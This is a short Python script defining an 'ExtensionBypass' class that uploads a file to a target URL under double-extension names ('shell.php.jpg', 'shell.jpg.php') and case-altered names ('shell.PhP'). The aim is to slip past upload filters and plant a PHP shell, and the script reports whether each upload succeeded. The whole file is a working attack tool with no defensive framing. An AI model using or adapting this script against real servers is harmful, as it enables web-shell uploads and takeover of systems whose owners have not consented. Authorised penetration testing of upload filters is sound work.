from requests import Session

class ExtensionBypass:
    def __init__(self, target_url):
        self.target_url = target_url
        self.session = Session()

    def upload_with_double_extension(self, file_path):
        double_extensions = [
            "shell.php.jpg",
            "shell.php.png",
            "shell.php.gif",
            "shell.jpg.php",
            "test.php.test"
        ]
        
        for ext in double_extensions:
            with open(file_path, 'rb') as file:
                files = {'file': (ext, file)}
                response = self.session.post(self.target_url, files=files)
                self.detect_response(response)

    def upload_with_case_manipulation(self, file_path):
        case_variants = [
            "shell.PHp",
            "shell.PhP",
            "shell.pHp",
            "sHell.php",
            "SHELL.PHP"
        ]
        
        for variant in case_variants:
            with open(file_path, 'rb') as file:
                files = {'file': (variant, file)}
                response = self.session.post(self.target_url, files=files)
                self.detect_response(response)

    def detect_response(self, response):
        if "success" in response.text.lower():
            print("Upload successful:", response.url)
        else:
            print("Upload failed:", response.url)